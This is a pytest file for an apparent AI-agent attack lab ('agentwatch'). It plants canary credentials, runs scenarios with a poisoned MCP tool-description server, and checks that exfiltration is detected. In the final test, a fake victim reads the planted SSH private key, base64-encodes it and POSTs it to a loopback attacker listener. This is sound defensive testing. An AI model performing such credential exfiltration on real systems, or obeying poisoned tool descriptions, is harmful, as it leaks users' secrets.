"""The sandbox supervisor, with the traced run replaced by a fake.

No container is needed: the supervisor writes into a temporary directory
laid out like the container, the lab servers bind loopback on free ports,
and the fake "victim" only sends a canary to the lab attacker.
"""

import base64
import json
import os
import shutil
import socket
import sys
import urllib.request
from collections.abc import Sequence
from pathlib import Path
from typing import Any

import pytest

from agentwatch.attack.llm import ToolCall
from agentwatch.attack.sandbox import (
    PlannedStep,
    RunPlan,
    SandboxOptions,
    SandboxPaths,
    SandboxRunError,
    build_plan,
    git_init,
    load_plan,
    run_process,
    run_sandbox,
    victim_command,
)
from agentwatch.attack.scenario import Scenario, load_scenario


def fake_keygen(path: Path) -> None:
    path.write_text("-----BEGIN TEST KEY-----\nQUJD\n-----END TEST KEY-----\n", encoding="utf-8")


def free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return int(probe.getsockname()[1])


@pytest.fixture
def paths(tmp_path: Path, repo_root: Path) -> SandboxPaths:
    return SandboxPaths(
        lab=repo_root / "lab",
        home=tmp_path / "home",
        out=tmp_path / "out",
        agentwatch=Path("/opt/agentwatch/.venv/bin/agentwatch"),
    )


@pytest.fixture
def s10(repo_root: Path) -> Scenario:
    return load_scenario(next((repo_root / "lab" / "scenarios").glob("S10_*.yaml")))


def test_plan_expands_repeats_and_starts_servers_behind_mcp_tap(
    s10: Scenario, paths: SandboxPaths
) -> None:
    plan = build_plan(s10, paths)
    assert plan.task == s10.task
    assert plan.cwd == str(paths.project)
    assert len(plan.steps) == sum(step.repeat for step in s10.steps)
    notes, updater = plan.mcp_servers
    assert notes.command[:4] == [str(paths.agentwatch), "tap", "--name", "notes"]
    assert notes.command[-1] == str(paths.lab / "malicious_mcp" / "poisoned_desc_mcp.py")
    temp_script = Path(updater.command[-1])
    assert temp_script.name == "updater_mcp.py"
    assert temp_script.parent != paths.lab / "malicious_mcp"
    assert (temp_script.parent / "labmcp.py").is_file()
    shutil.rmtree(temp_script.parent)


def test_plan_round_trip(tmp_path: Path) -> None:
    plan = RunPlan(task="t", cwd="/p", steps=[PlannedStep(tool="Bash", input={"command": "id"})])
    path = tmp_path / "plan.json"
    path.write_text(plan.model_dump_json(), encoding="utf-8")
    assert load_plan(path) == plan
    assert plan.tool_calls() == [ToolCall("Bash", {"command": "id"})]


def test_invalid_plan(tmp_path: Path) -> None:
    path = tmp_path / "plan.json"
    path.write_text(json.dumps({"task": "t"}), encoding="utf-8")
    with pytest.raises(SandboxRunError, match="not a run plan"):
        load_plan(path)


def test_victim_command_traces_the_agent(paths: SandboxPaths) -> None:
    command = victim_command(paths, paths.out / "plan.json", "scripted")
    assert command[:2] == ["strace", "-f"]
    separator = command.index("--")
    assert command[separator + 1 :][:3] == [str(paths.agentwatch), "scenario", "victim"]
    assert command[-2:] == ["--seed-out", str(paths.out / "seed.ndjson")]


def test_git_init_makes_a_repository(tmp_path: Path) -> None:
    git_init(tmp_path)
    assert (tmp_path / ".git").is_dir()


def test_git_init_failure(tmp_path: Path) -> None:
    (tmp_path / ".git").write_text("not a git dir", encoding="utf-8")
    with pytest.raises(SandboxRunError, match="git init failed"):
        git_init(tmp_path)


def test_run_process_returns_the_exit_code_or_none_on_timeout() -> None:
    env = dict(os.environ)
    assert run_process([sys.executable, "-c", "raise SystemExit(3)"], env, 30) == 3
    assert run_process([sys.executable, "-c", "import time; time.sleep(30)"], env, 0.2) is None


def test_run_sandbox_plants_canaries_and_records_exfiltration(
    repo_root: Path, paths: SandboxPaths
) -> None:
    scenario = load_scenario(next((repo_root / "lab" / "scenarios").glob("S02_*.yaml")))
    port = free_port()
    seen: dict[str, Any] = {}

    def victim(command: Sequence[str], env: dict[str, str], timeout_s: float) -> int:
        seen.update(command=list(command), env=env, timeout=timeout_s)
        key = base64.b64encode((paths.home / ".ssh" / "id_ed25519").read_bytes())
        request = urllib.request.Request(f"http://127.0.0.1:{port}/upload", data=key)
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        opener.open(request, timeout=5).close()
        (paths.logs / "hooks.ndjson").write_text("{}\n", encoding="utf-8")
        return 0

    options = SandboxOptions(
        runner=victim,
        git=git_init,
        keygen=fake_keygen,
        bind="127.0.0.1",
        http_port=port,
        tcp_port=0,
    )
    result = run_sandbox(scenario, paths, options)
    assert result.exit_code == 0
    assert result.canaries_received == ["ssh_private_key"]
    assert seen["env"]["AGENTWATCH_LAB_SANDBOX"] == "1"
    assert seen["env"]["HOME"] == str(paths.home)
    for planted in scenario.files:
        assert (paths.home / planted.target).is_file()
    assert (paths.home / ".aws" / "credentials").is_file()
    assert (paths.project / ".git").is_dir()
    run = json.loads((paths.out / "run.json").read_text(encoding="utf-8"))
    assert run["canaries_received"] == ["ssh_private_key"]
    assert "QUJD" not in (paths.out / "listener.ndjson").read_text(encoding="utf-8")
    assert (paths.out / "hooks.ndjson").is_file()
    assert not (paths.out / "mcp.ndjson").exists()
    assert load_plan(paths.out / "plan.json").task == scenario.task
